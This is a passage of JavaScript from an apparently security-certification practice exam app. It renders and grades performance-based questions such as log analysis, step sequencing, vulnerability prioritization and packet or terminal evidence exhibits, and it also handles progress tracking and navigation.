      (q.remediations||[]).map(r=>`<option ${ansCopy.remediation===r?'selected':''}>${esc(r)}</option>`).join('');
    sel.onchange=()=>{ if(!sel.value)return; if(!S.answers[q.id])S.answers[q.id]={...ansCopy}; S.answers[q.id].remediation=sel.value; updatePBQProgress(q.id); updateNavigator(); renderQ(); };
    q3Div.appendChild(sel);
  }
  if(inReview&&ansCopy.remediation!==q.correctRemediation) q3Div.innerHTML+=`<div style="font-size:11px;color:var(--success);margin-top:4px">✓ Correct: ${esc(q.correctRemediation)}</div>`;
  qPanel.appendChild(q3Div);

  // Affected asset
  const q4Div=document.createElement('div');
  const isQ4Correct=inReview&&ansCopy.affectedAsset===q.correctAsset;
  q4Div.innerHTML=`<label style="font-size:13px;font-weight:600;color:var(--text);display:block;margin-bottom:6px">(d) Affected asset:</label>
  <select class="acl-select" style="min-width:min(300px,100%);max-width:100%;${inReview?(isQ4Correct?'border-color:var(--success);background:var(--success-dim)':'border-color:var(--danger);background:var(--danger-dim)'):''}"
    ${inReview?'disabled':''} data-on-change="updateLogAns('${q.id}','affectedAsset',this.value)">
    <option value="">— Select affected asset —</option>
    ${(q.affectedAssets||[]).map(a=>`<option ${ansCopy.affectedAsset===a?'selected':''}>${esc(a)}</option>`).join('')}
  </select>
  ${inReview&&!isQ4Correct?`<div style="font-size:11px;color:var(--success);margin-top:3px">✓ Correct: ${esc(q.correctAsset)}</div>`:''}`;
  qPanel.appendChild(q4Div);

  card.appendChild(qPanel);
}

function filterLogs(input, id) {
  const q=input.value.toLowerCase();
  document.querySelectorAll(`#${id} .log-line`).forEach(l=>{
    l.style.display=!q||l.textContent.toLowerCase().includes(q)?'':'none';
  });
}
function updateLogAns(qid, key, val) {
  if(!S.answers[qid]) S.answers[qid]={};
  S.answers[qid][key]=val;
  updateNavigator();
}

function createDragChip(label, qid, zone) {
  const chip=document.createElement('div');
  chip.className='drag-chip';
  chip.draggable=!S.reviewMode;
  if(S.reviewMode) chip.style.cursor='default';
  chip.innerHTML=`<span class="drag-handle">⣿</span>${esc(label)}`;
  chip.addEventListener('dragstart',e=>{
    e.dataTransfer.setData('text/plain',label);
    chip.classList.add('dragging');
  });
  chip.addEventListener('dragend',()=>chip.classList.remove('dragging'));
  return chip;
}

// ============================================================
// PBQ: SEQUENCE
// ============================================================
function _seqState(q){
  const ans=S.answers[q.id];
  if(ans && !Array.isArray(ans) && Array.isArray(ans.order)) return {order:[...ans.order], invalidId:ans.invalidId||null};
  if(Array.isArray(ans)) return {order:[...ans], invalidId:null};
  return {order:q.items.map(i=>i.id), invalidId:null};
}
function _seqCommit(q, st){
  S.answers[q.id]={order:[...st.order], invalidId:st.invalidId||null};
  updatePBQProgress(q.id);
  updateNavigator();
  renderQ();
}
function _seqMove(q, st, id, delta){
  const i=st.order.indexOf(id);
  const j=i+delta;
  if(i<0||j<0||j>=st.order.length) return;
  const next=[...st.order];
  next.splice(i,1);
  next.splice(j,0,id);
  st.order=next;
  _seqCommit(q, st);
}
function _seqInvalid(q, st, id){
  st.order=st.order.filter(x=>x!==id);
  if(st.invalidId && st.invalidId!==id) st.order.push(st.invalidId);
  st.invalidId=id;
  _seqCommit(q, st);
}
function _seqRestore(q, st){
  if(st.invalidId){ st.order.push(st.invalidId); st.invalidId=null; _seqCommit(q, st); }
}

function renderPBQSequence(q, card, ans) {
  const inReview=S.reviewMode;
  const st=_seqState(q);
  renderPBQProgress(q, card, S.answers[q.id]||null);

  if (q.scenario) {
    const sc=document.createElement('div');sc.className='pbq-scenario';
    sc.innerHTML=`<strong>Scenario:</strong> ${esc(q.scenario)}`;
    card.appendChild(sc);
  }

  if(!inReview){
    const help=document.createElement('div');
    help.style.cssText='font-size:11.5px;color:var(--text-dim);margin-bottom:10px;line-height:1.6';
    help.textContent='Use ↑ / ↓ to reorder. Use “Not a step” to move an item into the invalid zone. Order is graded against the expected sequence.';
    card.appendChild(help);
  }

  const title=document.createElement('div');
  title.style.cssText='font-size:11px;font-weight:800;text-transform:uppercase;letter-spacing:0.6px;color:var(--text-muted);margin-bottom:8px;';
  title.textContent='Correct Sequence';
  card.appendChild(title);

  const expected=[...q.items].filter(i=>!i.invalid).sort((a,b)=>a.correctPosition-b.correctPosition).map(i=>i.id);
  const list=document.createElement('div');list.className='seq-list';list.id=`seq-${q.id}`;

  if(!st.order.length && !st.invalidId){
    list.innerHTML='<div style="color:var(--text-dim);font-size:12px;padding:10px">All items placed.</div>';
  }
  st.order.forEach((id,idx)=>{
    const item=q.items.find(i=>i.id===id);
    if(!item) return;
    const row=document.createElement('div');
    row.className='seq-item';
    row.dataset.id=id;
    row.style.cssText='display:flex;align-items:center;gap:8px;';
    const posOk=inReview && expected[idx]===id;
    if(inReview) row.classList.add(posOk?'correct':'incorrect');
    row.innerHTML=`<span class="seq-num">${idx+1}</span>
      <div style="flex:1;font-size:13px;line-height:1.45">${esc(item.label)}</div>
      ${inReview?`<span style="font-size:11px;color:${posOk?'var(--success)':'var(--danger)'};white-space:nowrap">${posOk?'✓':'✗ → #'+(expected.indexOf(id)+1)}</span>`:''}`;
    if(!inReview){
      const mk=(label,title2,fn,disabled)=>{
        const b=document.createElement('button');
        b.className='xbtn';b.textContent=label;b.title=title2||label;
        b.style.cssText='padding:4px 8px;font-size:12px;line-height:1';
        if(disabled)b.disabled=true;
        b.onclick=fn;return b;
      };
      row.appendChild(mk('↑','Move up',()=>_seqMove(q,st,id,-1),idx===0));
      row.appendChild(mk('↓','Move down',()=>_seqMove(q,st,id,1),idx===st.order.length-1));
      const inv=document.createElement('button');
      inv.className='xbtn';inv.textContent='Not a step';
      inv.style.cssText='padding:4px 8px;font-size:11px;line-height:1';
      inv.onclick=()=>_seqInvalid(q,st,id);
      row.appendChild(inv);
    }
    list.appendChild(row);
  });
  card.appendChild(list);

  const invTitle=document.createElement('div');
  invTitle.style.cssText='font-size:11px;font-weight:800;text-transform:uppercase;letter-spacing:0.6px;color:var(--warning);margin:14px 0 8px;';
  invTitle.textContent='Invalid Step Zone';
  card.appendChild(invTitle);

  const invZone=document.createElement('div');
  invZone.className='dnd-zone';
  const invalidItem=q.items.find(i=>i.invalid);
  const placedItem=st.invalidId?q.items.find(i=>i.id===st.invalidId):null;
  const zoneOk=inReview && placedItem && invalidItem && placedItem.id===invalidItem.id;
  invZone.style.borderColor=inReview?(zoneOk?'var(--success)':'var(--danger)'):'var(--border)';
  invZone.setAttribute('aria-label','Invalid step zone');

  if(placedItem){
    const chip=document.createElement('div');chip.className='drag-chip';chip.style.cursor='default';
    chip.innerHTML=`<span class="drag-handle">⣿</span>${esc(placedItem.label)}`;
    invZone.appendChild(chip);
    if(inReview){
      const badge=document.createElement('div');
      badge.style.cssText=`font-size:11px;margin-top:6px;color:${zoneOk?'var(--success)':'var(--danger)'}`;
      badge.textContent=zoneOk?'✓ Correct — this step is not part of the process':'✗ This step is valid and belongs in the sequence';
      invZone.appendChild(badge);
    } else {
      const back=document.createElement('button');
      back.className='xbtn';back.textContent='Return to sequence';
      back.style.cssText='margin-top:8px;padding:4px 10px;font-size:11px';
      back.onclick=()=>_seqRestore(q,st);
      invZone.appendChild(back);
    }
  } else {
    invZone.innerHTML=`<div style="color:var(--text-dim);font-size:12px;font-style:italic">${inReview?'No invalid step was identified.':'Select “Not a step” on the incorrect item to move it here.'}</div>`;
    if(inReview && invalidItem){
      const hint=document.createElement('div');
      hint.style.cssText='font-size:11px;color:var(--success);margin-top:6px';
      hint.textContent='✓ Correct invalid step: '+invalidItem.label;
      invZone.appendChild(hint);
    }
  }
  card.appendChild(invZone);
}

// ============================================================
// PBQ: PLACEMENT
// ============================================================
function _placeCommit(q, ansCopy){
  S.answers[q.id]={...ansCopy};
  updatePBQProgress(q.id);
  updateNavigator();
  renderQ();
}
function renderPBQPlacement(q, card, ans) {
  const inReview = S.reviewMode;
  const ansCopy = ans ? JSON.parse(JSON.stringify(ans)) : {};
  renderPBQProgress(q, card, ansCopy);

  if (q.scenario) { const sc=document.createElement('div');sc.className='pbq-scenario';sc.innerHTML=`<strong>Scenario:</strong> ${esc(q.scenario)}`;card.appendChild(sc); }

  const placed=new Set(Object.values(ansCopy).flat());
  const layout=document.createElement('div');layout.className='dnd-layout';

  const bank=document.createElement('div');bank.className='dnd-bank';bank.style.flex='0 0 240px';
  bank.innerHTML='<h4>Components</h4>';
  bank.addEventListener('dragover',e=>e.preventDefault());
  bank.addEventListener('drop',e=>{
    e.preventDefault();const id=e.dataTransfer.getData('text/plain');
    Object.keys(ansCopy).forEach(zid=>{ansCopy[zid]=(ansCopy[zid]||[]).filter(x=>x!==id);});
    _placeCommit(q, ansCopy);
  });

  q.items.forEach(item=>{
    if(placed.has(item.id)) return;
    const chip=document.createElement('div');chip.className='drag-chip';chip.style.cssText='margin-bottom:6px;width:100%;flex-wrap:wrap';
    chip.draggable=!inReview;
    chip.innerHTML=`<svg class="ico chip-ico"><use href="#i-${item.icon||'shield'}"/></svg>${esc(item.label)}`;
    chip.addEventListener('dragstart',e=>{e.dataTransfer.setData('text/plain',item.id);chip.classList.add('dragging');});
    chip.addEventListener('dragend',()=>chip.classList.remove('dragging'));
    if(!inReview){
      const sel=document.createElement('select');
      sel.className='acl-select';
      sel.style.cssText='width:100%;margin-top:5px;font-size:11px';
      sel.innerHTML='<option value="">Assign to zone…</option>'+q.zones.map(z=>`<option value="${z.id}">${esc(z.label)}</option>`).join('');
      sel.onchange=()=>{
        if(!sel.value)return;
        Object.keys(ansCopy).forEach(zid=>{ansCopy[zid]=(ansCopy[zid]||[]).filter(x=>x!==item.id);});
        if(!ansCopy[sel.value])ansCopy[sel.value]=[];
        ansCopy[sel.value].push(item.id);
        _placeCommit(q, ansCopy);
      };
      sel.addEventListener('click',e=>e.stopPropagation());
      chip.appendChild(sel);
    }
    bank.appendChild(chip);
  });
  layout.appendChild(bank);

  const zonesWrap=document.createElement('div');zonesWrap.className='dnd-zones';

  q.zones.forEach(zone=>{
    const zoneEl=document.createElement('div');zoneEl.className='dnd-zone';
    const zoneItems=(ansCopy[zone.id]||[]);
    const correctItems=q.items.filter(i=>i.correct===zone.id);
    if(inReview){
      const allCorrect=correctItems.every(ci=>zoneItems.includes(ci.id))&&zoneItems.every(zi=>correctItems.some(ci=>ci.id===zi));
      zoneEl.classList.add(allCorrect?'correct':'incorrect');
    }
    const lbl=document.createElement('div');lbl.className='dnd-zone-label';lbl.textContent=zone.label;
    zoneEl.appendChild(lbl);
    if(zone.desc){const d=document.createElement('div');d.style.cssText='font-size:10px;color:var(--text-dim);margin-bottom:4px';d.textContent=zone.desc;zoneEl.appendChild(d);}

    zoneItems.forEach(itemId=>{
      const item=q.items.find(i=>i.id===itemId);
      if(!item)return;
      const chip=document.createElement('div');chip.className='drag-chip';chip.style.cssText='margin-bottom:4px;flex-wrap:wrap';chip.draggable=!inReview;
      chip.innerHTML=`<svg class="ico chip-ico"><use href="#i-${item.icon||'shield'}"/></svg>${esc(item.label)}`;
      if(inReview){
        chip.style.cursor='default';
        const isCorrect=item.correct===zone.id;
        chip.style.borderColor=isCorrect?'var(--success)':'var(--danger)';
        const mk=document.createElement('span');
        mk.style.cssText=`margin-left:auto;font-size:11px;color:${isCorrect?'var(--success)':'var(--danger)'}`;
        mk.textContent=isCorrect?'✓':'✗';
        chip.appendChild(mk);
      } else {
        const rm=document.createElement('button');
        rm.className='xbtn';rm.textContent='✕';rm.title='Remove from zone';
        rm.style.cssText='padding:1px 6px;font-size:10px;margin-left:auto';
        rm.onclick=()=>{ ansCopy[zone.id]=zoneItems.filter(x=>x!==item.id); _placeCommit(q, ansCopy); };
        chip.appendChild(rm);
      }
      chip.addEventListener('dragstart',e=>{e.dataTransfer.setData('text/plain',item.id);chip.classList.add('dragging');});
      chip.addEventListener('dragend',()=>chip.classList.remove('dragging'));
      zoneEl.appendChild(chip);
    });

    if(!inReview){
      zoneEl.addEventListener('dragover',e=>{e.preventDefault();zoneEl.classList.add('drag-over');});
      zoneEl.addEventListener('dragleave',()=>zoneEl.classList.remove('drag-over'));
      zoneEl.addEventListener('drop',e=>{
        e.preventDefault();zoneEl.classList.remove('drag-over');
        const id=e.dataTransfer.getData('text/plain');
        Object.keys(ansCopy).forEach(zid=>{ansCopy[zid]=(ansCopy[zid]||[]).filter(x=>x!==id);});
        if(!ansCopy[zone.id])ansCopy[zone.id]=[];
        ansCopy[zone.id].push(id);
        _placeCommit(q, ansCopy);
      });
    }
    zonesWrap.appendChild(zoneEl);
  });

  layout.appendChild(zonesWrap);
  card.appendChild(layout);
}

// ============================================================
// PBQ: COMPLIANCE MATCHING
// ============================================================
function renderPBQCompliance(q, card, ans) {
  const ansCopy=ans?{...ans}:{};
  const inReview=S.reviewMode;
  renderPBQProgress(q,card,ansCopy);

  if(q.scenario){const sc=document.createElement('div');sc.className='pbq-scenario';sc.innerHTML=`<strong>Scenario:</strong> ${esc(q.scenario)}`;card.appendChild(sc);}

  const layout=document.createElement('div');layout.className='compliance-layout';

  q.pairs.forEach(pair=>{
    const row=document.createElement('div');row.className='compliance-row';
    const isCorrect=inReview&&ansCopy[pair.id]===pair.correct;
    if(inReview) row.classList.add(isCorrect?'correct':'incorrect');

    const scenario=document.createElement('div');scenario.className='compliance-scenario';
    scenario.textContent=pair.scenario;

    const sel=document.createElement('select');sel.className='compliance-select';
    sel.disabled=inReview;
    const defOpt=document.createElement('option');defOpt.value='';defOpt.textContent='— Select framework —';
    sel.appendChild(defOpt);

    (q.frameworks||[]).forEach(fw=>{
      const opt=document.createElement('option');opt.value=fw;opt.textContent=fw;
      if(ansCopy[pair.id]===fw)opt.selected=true;
      sel.appendChild(opt);
    });

    sel.addEventListener('change',()=>{
      if(!S.answers[q.id])S.answers[q.id]={...ansCopy};
      S.answers[q.id][pair.id]=sel.value;
      updatePBQProgress(q.id);updateNavigator();
    });

    row.appendChild(scenario);row.appendChild(sel);
    if(inReview&&!isCorrect){
      const hint=document.createElement('div');hint.style.cssText='font-size:11px;color:var(--success);width:100%;margin-top:2px;';
      hint.textContent=`✓ Correct: ${pair.correct}`;row.appendChild(hint);
    }
    layout.appendChild(row);
  });
  card.appendChild(layout);
}

// ============================================================
// PBQ: VULNERABILITY SCAN
// ============================================================
function renderPBQVulnScan(q, card, ans) {
  const ansCopy=ans?{...ans}:{priorityQueue:[],remediations:{}};
  if(!ansCopy.priorityQueue)ansCopy.priorityQueue=[];
  if(!ansCopy.remediations)ansCopy.remediations={};
  const inReview=S.reviewMode;
  renderPBQProgress(q,card,ansCopy);

  if(q.scenario){const sc=document.createElement('div');sc.className='pbq-scenario';sc.innerHTML=`<strong>Scenario:</strong> ${esc(q.scenario)}`;card.appendChild(sc);}

  // Findings table
  const wrap=document.createElement('div');wrap.className='vuln-table-wrap';
  let html=`<table class="vuln-table"><thead><tr>
    <th>CVE ID</th><th>CVSS</th><th>Asset</th><th>Criticality</th><th>Exploit</th><th>System/Finding</th>
    ${!inReview?'<th>Action</th>':'<th>Status</th>'}
  </tr></thead><tbody>`;

  const priorityIds=new Set(ansCopy.priorityQueue);

  q.findings.forEach(f=>{
    const cvssClass=f.cvss>=9?'cvss-critical':f.cvss>=7?'cvss-high':f.cvss>=4?'cvss-medium':'cvss-low';
    const exploitClass=f.exploit==='Active'?'exploit-active':f.exploit==='PoC'?'exploit-poc':'exploit-none';
    const critClass=f.assetCrit==='High'?'asset-high':f.assetCrit==='Med'?'asset-med':'asset-low';
    const inPriority=priorityIds.has(f.id);
    const rowStyle=inPriority?'background:rgba(231,76,60,0.05);':'';

    html+=`<tr style="${rowStyle}">
      <td style="font-family:var(--font-mono);font-size:11px;color:var(--code-cyan)">${esc(f.cve)}</td>
      <td><span class="cvss-badge ${cvssClass}">${f.cvss}</span></td>
      <td style="font-size:11px;max-width:140px">${esc(f.asset)}</td>
      <td><span class="asset-crit ${critClass}">${esc(f.assetCrit)}</span></td>
      <td><span class="exploit-badge ${exploitClass}">${esc(f.exploit)}</span></td>
      <td style="font-size:11px;max-width:180px">${esc(f.system)}</td>`;

    if(inReview){
      const inP=ansCopy.priorityQueue.includes(f.id);
      const remAns=ansCopy.remediations[f.id];
      const remCorrect=remAns===f.correctAction;
      const priorityCorrect=f.priority?ansCopy.priorityQueue.indexOf(f.id)+1===f.priority:true;
      if(inP) html+=`<td style="font-size:11px"><span style="color:${priorityCorrect?'var(--success)':'var(--danger)'}">Priority #${ansCopy.priorityQueue.indexOf(f.id)+1}${!priorityCorrect?' (wrong order)':''}</span></td>`;
      else html+=`<td style="font-size:11px"><span style="color:${remCorrect?'var(--success)':'var(--danger)'}">${esc(remAns||'—')}${!remCorrect?` → ${esc(f.correctAction)}`:''}</span></td>`;
    } else {
      if(inPriority){
        html+=`<td><span style="color:var(--danger);font-size:11px;font-weight:700">Priority #${ansCopy.priorityQueue.indexOf(f.id)+1}</span></td>`;
      } else {
        html+=`<td><select class="acl-select" style="font-size:11px" data-on-change="updateVulnRemediation('${q.id}','${f.id}',this.value)">
          <option value="">— Select —</option>
          ${(q.remediationOptions||[]).map(r=>`<option ${ansCopy.remediations[f.id]===r?'selected':''}>${esc(r)}</option>`).join('')}
        </select></td>`;
      }
    }
    html+='</tr>';
  });
  html+='</tbody></table>';
  wrap.innerHTML=html;
  card.appendChild(wrap);

  // Priority queue
  const pq=document.createElement('div');pq.className='priority-queue';
  pq.innerHTML=`<h4>Priority Remediation Queue (drag top 3 from table above):</h4>`;
  const slots=document.createElement('div');slots.className='priority-slots';

  for(let i=0;i<q.prioritySlots;i++){
    const slot=document.createElement('div');slot.className='priority-slot'+(ansCopy.priorityQueue[i]?' filled':'');
    const fId=ansCopy.priorityQueue[i];
    const f=fId?q.findings.find(f=>f.id===fId):null;
    slot.innerHTML=`<span class="priority-num">#${i+1}</span>${f?`<span style="font-family:var(--font-mono);font-size:11px;color:var(--code-cyan)">${esc(f.cve)}</span> — ${esc(f.system)}`:'<span style="color:var(--text-dim);font-style:italic">Drop vulnerability here</span>'}`;

    if(!inReview){
      slot.addEventListener('dragover',e=>{e.preventDefault();slot.classList.add('drag-over');});
      slot.addEventListener('dragleave',()=>slot.classList.remove('drag-over'));
      slot.addEventListener('drop',e=>{
        e.preventDefault();slot.classList.remove('drag-over');
        const fid=e.dataTransfer.getData('text/plain');
        if(!ansCopy.priorityQueue)ansCopy.priorityQueue=[];
        const existing=ansCopy.priorityQueue.indexOf(fid);
        if(existing>=0)ansCopy.priorityQueue.splice(existing,1);
        ansCopy.priorityQueue.splice(i,0,fid);
        ansCopy.priorityQueue=ansCopy.priorityQueue.slice(0,q.prioritySlots);
        S.answers[q.id]={...ansCopy};
        updatePBQProgress(q.id);updateNavigator();renderQ();
      });
    }
    slots.appendChild(slot);
  }
  if(!inReview){
    const picker=document.createElement('div');
    picker.style.cssText='display:grid;gap:6px;margin:10px 0';
    picker.innerHTML='<div style="font-size:11px;color:var(--text-dim)">Tap to build the queue (keyboard / mobile alternative to dragging):</div>';
    for(let i=0;i<q.prioritySlots;i++){
      const sel=document.createElement('select');sel.className='acl-select';
      const current=(ansCopy.priorityQueue||[])[i];
      sel.innerHTML=`<option value="">#${i+1} — select finding</option>`+
        q.findings.filter(f=>current===f.id||!(ansCopy.priorityQueue||[]).includes(f.id))
          .map(f=>`<option value="${f.id}" ${current===f.id?'selected':''}>${esc(f.cve)} — ${esc(String(f.system).slice(0,70))}</option>`).join('');
      sel.onchange=()=>{
        let queue=(ansCopy.priorityQueue||[]).filter(x=>x!==sel.value);
        if(sel.value){ queue.splice(i,0,sel.value); }
        ansCopy.priorityQueue=queue.slice(0,q.prioritySlots);
        S.answers[q.id]={...ansCopy};
        updatePBQProgress(q.id);updateNavigator();renderQ();
      };
      picker.appendChild(sel);
    }
    pq.appendChild(picker);
  }
  pq.appendChild(slots);
  card.appendChild(pq);

  // Make table rows draggable for priority queue
  setTimeout(()=>{
    const rows=card.querySelectorAll('.vuln-table tbody tr');
    rows.forEach((row,i)=>{
      const f=q.findings[i];if(!f)return;
      row.draggable=!inReview;row.style.cursor=inReview?'default':'grab';
      row.addEventListener('dragstart',e=>{e.dataTransfer.setData('text/plain',f.id);});
    });
  },50);
}

function updateVulnRemediation(qid,fid,val){
  if(!S.answers[qid])S.answers[qid]={priorityQueue:[],remediations:{}};
  if(!S.answers[qid].remediations)S.answers[qid].remediations={};
  S.answers[qid].remediations[fid]=val;
  updatePBQProgress(qid);updateNavigator();
}

// ============================================================
// PBQ: CRYPTO CONFIGURATION
// ============================================================
function renderPBQCrypto(q, card, ans) {
  const ansCopy=ans?{...ans}:{};
  const inReview=S.reviewMode;
  renderPBQProgress(q,card,ansCopy);

  if(q.scenario){const sc=document.createElement('div');sc.className='pbq-scenario';sc.innerHTML=`<strong>Scenario:</strong> ${esc(q.scenario)}`;card.appendChild(sc);}

  const flow=document.createElement('div');flow.className='crypto-flow';

  q.nodes.forEach((node,i)=>{
    const nodeEl=document.createElement('div');nodeEl.className='crypto-node';
    const isCorrect=inReview&&ansCopy[node.id]===node.correct;

    nodeEl.innerHTML=`<div class="crypto-node-icon">${node.icon?`<svg class="ico"><use href="#i-${node.icon}"/></svg>`:''}</div>
      <div style="flex:1"><div class="crypto-node-label">${esc(node.question)}</div></div>`;

    const sel=document.createElement('select');
    sel.className=`crypto-select${inReview?(isCorrect?' correct':' incorrect'):''}`;
    sel.disabled=inReview;
    const defOpt=document.createElement('option');defOpt.value='';defOpt.textContent='— Select —';
    sel.appendChild(defOpt);
    node.options.forEach(opt=>{
      const o=document.createElement('option');o.value=opt;o.textContent=opt;
      if(ansCopy[node.id]===opt)o.selected=true;
      sel.appendChild(o);
    });
    sel.addEventListener('change',()=>{
      if(!S.answers[q.id])S.answers[q.id]={...ansCopy};
      S.answers[q.id][node.id]=sel.value;
      updatePBQProgress(q.id);updateNavigator();
    });
    nodeEl.appendChild(sel);

    if(inReview&&!isCorrect){
      const hint=document.createElement('div');hint.style.cssText='font-size:11px;color:var(--success);margin-top:4px;width:100%;';
      hint.textContent=`✓ Correct: ${node.correct}`;
      nodeEl.appendChild(hint);
    }
    flow.appendChild(nodeEl);
    if(i<q.nodes.length-1){
      const arrow=document.createElement('div');arrow.className='crypto-arrow';arrow.textContent='↓';
      flow.appendChild(arrow);
    }
  });
  card.appendChild(flow);
}

// ============================================================
// PBQ: EVIDENCE EXHIBITS (log / terminal / packet / table)
// ============================================================
function renderEvidence(q, card){
  const ev=q.evidence;
  if(!ev) return;
  const box=document.createElement('div');
  box.className='pbq-evidence';
  let body='';
  if(ev.type==='terminal'){
    body=(ev.lines||[]).map(l=>`<div><span class="term-ts">[${esc(l.ts)}]</span><span style="color:var(--text-dim)">${esc(l.user)}@${esc(l.host)}</span><br><span class="term-cmd">${esc(l.cmd)}</span><div class="term-out">${(l.out||[]).map(x=>esc(x)).join('\n')}</div></div>`).join('');
  } else if(ev.type==='packet'){
    body=`<table class="ev-table"><thead><tr><th>#</th><th>Time</th><th>Source</th><th>Destination</th><th>Proto</th><th>Len</th><th>Info</th></tr></thead><tbody>`+
      (ev.packets||[]).map(p=>`<tr><td>${p.no}</td><td>${esc(p.time)}</td><td>${esc(p.src)}</td><td>${esc(p.dst)}</td><td>${esc(p.proto)}</td><td>${p.length}</td><td style="max-width:340px">${esc(p.info)}</td></tr>`).join('')+
      `</tbody></table>`;
  } else if(ev.type==='log'){
    body=`<div class="log-content">`+(ev.lines||[]).map(l=>`<div class="log-line"><span class="ts">[${esc(l.ts)}]</span> <span style="color:var(--text-dim)">${esc(l.level||'info')}</span> ${esc(l.msg)}</div>`).join('')+`</div>`;
  } else if(ev.type==='text'){
    body=`<pre class="ev-text">${(ev.lines||[]).map(x=>esc(x)).join('\n')}</pre>`;
  } else if(ev.type==='table'){
    body=`<table class="ev-table"><thead><tr>${(ev.columns||[]).map(c=>`<th>${esc(c)}</th>`).join('')}</tr></thead><tbody>`+
      (ev.rows||[]).map(r=>`<tr>${r.map(c=>`<td>${esc(c)}</td>`).join('')}</tr>`).join('')+`</tbody></table>`;
  }
  box.innerHTML=`<div class="pbq-evidence-h"><svg class="ico" style="width:12px;height:12px"><use href="#i-file"/></svg>${esc(ev.title||'Evidence Exhibit')}</div><div class="pbq-evidence-b">${body}</div>`;
  card.appendChild(box);
}

// ============================================================
// PBQ: TASK SETS (terminal forensics, packet capture)
// ============================================================
function renderPBQTaskBlock(q, card, task, n){
  const inReview=S.reviewMode;
  const ans=S.answers[q.id]||{};
  const chosen=ans[task.id];
  const box=document.createElement('div');
  box.className='pbq-task';
  const label=document.createElement('div');
  label.className='pbq-task-q';
  label.textContent=`${n+1}. ${task.prompt}`;
  box.appendChild(label);
  const opts=document.createElement('div');
  opts.className='pbq-task-opts';
  task.options.forEach(o=>{
    const b=document.createElement('button');
    b.type='button';b.className='pbq-task-opt';b.textContent=o;
    if(inReview){
      b.disabled=true;
      if(o===task.correct) b.classList.add('correct');
      else if(chosen===o) b.classList.add('incorrect');
    } else {
      if(chosen===o) b.classList.add('selected');
      b.onclick=()=>{
        const next={...(S.answers[q.id]||{})};
        next[task.id]=o;
        S.answers[q.id]=next;
        updatePBQProgress(q.id);
        updateNavigator();
        renderQ();
      };
    }
    opts.appendChild(b);
  });
  box.appendChild(opts);
  if(inReview){
    const hint=document.createElement('div');
    hint.className='pbq-task-exp';
    hint.innerHTML=(chosen===task.correct?'✓ Correct. ':'✗ Correct answer: <strong>'+esc(task.correct)+'</strong>. ')+(task.explain?esc(task.explain):'');
    box.appendChild(hint);
  }
  card.appendChild(box);
}

function renderPBQTerminal(q, card, ans){
  renderPBQProgress(q, card, ans||{});
  if(q.scenario){const sc=document.createElement('div');sc.className='pbq-scenario';sc.innerHTML=`<strong>Scenario:</strong> ${esc(q.scenario)}`;card.appendChild(sc);}
  renderEvidence(q, card);
  (q.tasks||[]).forEach((t,i)=>renderPBQTaskBlock(q, card, t, i));
}

function renderPBQPacket(q, card, ans){
  renderPBQProgress(q, card, ans||{});
  if(q.scenario){const sc=document.createElement('div');sc.className='pbq-scenario';sc.innerHTML=`<strong>Scenario:</strong> ${esc(q.scenario)}`;card.appendChild(sc);}
  renderEvidence(q, card);
  (q.tasks||[]).forEach((t,i)=>renderPBQTaskBlock(q, card, t, i));
}

// ============================================================
// PBQ PROGRESS INDICATOR
// ============================================================
function renderPBQProgress(q, card, ans) {
  const total = getPBQTotal(q);
  const done = getPBQDone(q, ans);
  const wrap = document.createElement('div');
  wrap.className = 'pbq-progress';
  wrap.id = `pbq-progress-${q.id}`;
  wrap.innerHTML = `
    <div class="pbq-progress-bar-bg"><div class="pbq-progress-bar" style="width:${total?Math.round(done/total*100):0}%"></div></div>
    <div class="pbq-progress-text">${done} / ${total} tasks completed</div>
  `;
  card.appendChild(wrap);
}

function getPBQTotal(q) {
  switch(q.type){
    case 'pbq-firewall': return q.rules.filter(r=>!r.locked).length;
    case 'pbq-log': return 4;
    case 'pbq-sequence': return q.items.filter(i=>!i.invalid).length+1;
    case 'pbq-placement': return q.items.length;
    case 'pbq-compliance': return q.pairs.length;
    case 'pbq-vulnscan': return q.prioritySlots + (q.findings.length-q.prioritySlots);
    case 'pbq-crypto': return q.nodes.length;
    case 'pbq-terminal':
    case 'pbq-packet': return (q.tasks||[]).length;
    default: return 1;
  }
}
function getPBQDone(q, ans) {
  if(!ans) return 0;
  switch(q.type){
    case 'pbq-firewall': return q.rules.filter(r=>!r.locked&&ans[r.id]).length;
    case 'pbq-log': return [ans.attackType,ans.attackerIP,ans.remediation,ans.affectedAsset].filter(Boolean).length;
    case 'pbq-sequence': {
      const order=Array.isArray(ans)?ans:(Array.isArray(ans.order)?ans.order:[]);
      const inv=(ans.invalidId||ans.invalidPlaced)?1:0;
      return Math.min(order.length+inv, getPBQTotal(q));
    }
    case 'pbq-placement': return Object.values(ans).flat().length;
    case 'pbq-compliance': return Object.values(ans).filter(Boolean).length;
    case 'pbq-vulnscan': return ((ans.priorityQueue||[]).length)+(Object.values(ans.remediations||{}).filter(Boolean).length);
    case 'pbq-crypto': return Object.values(ans).filter(Boolean).length;
    case 'pbq-terminal':
    case 'pbq-packet': return (q.tasks||[]).filter(t=>ans[t.id]).length;
    default: return 0;
  }
}

function updatePBQProgress(qid) {
  const q=S.questions.find(x=>x.id===qid);
  const wrap=document.getElementById(`pbq-progress-${qid}`);
  if(!q||!wrap)return;
  const ans=S.answers[qid];
  const total=getPBQTotal(q);const done=getPBQDone(q,ans);
  const bar=wrap.querySelector('.pbq-progress-bar');
  const txt=wrap.querySelector('.pbq-progress-text');
  if(bar)bar.style.width=`${total?Math.round(done/total*100):0}%`;
  if(txt)txt.textContent=`${done} / ${total} tasks completed`;
}

// ============================================================
// NAVIGATION
// ============================================================
function goTo(idx) {
  if(S.reviewMode){ openReviewItem(idx); return; }
  S._scrollTop = true;
  recordQuestionTime(S.questions[S.currentIdx]?.id);
  S.currentIdx = idx;
  startQuestionTimer(S.questions[idx]?.id);
  renderQ();
}
function prevQ() {
  if (S.currentIdx > 0) {
    S._scrollTop = true;
    recordQuestionTime(S.questions[S.currentIdx]?.id);
    S.currentIdx--;
    startQuestionTimer(S.questions[S.currentIdx]?.id);
    renderQ();
  }
}
function nextQ() {
  if (S.currentIdx < S.questions.length - 1) {
    S._scrollTop = true;
    recordQuestionTime(S.questions[S.currentIdx]?.id);
    S.currentIdx++;
    startQuestionTimer(S.questions[S.currentIdx]?.id);
    renderQ();
  }
}
function toggleFlag() {
  const q=S.questions[S.currentIdx];if(!q)return;
  if(S.flags.has(q.id))S.flags.delete(q.id);else S.flags.add(q.id);
  renderQ();
}

// ============================================================
// END EXAM / SCORING
// ============================================================
function triggerEndExam() { if(S.reviewMode){showScreen('results-screen');return;}
  const total=S.questions.length;
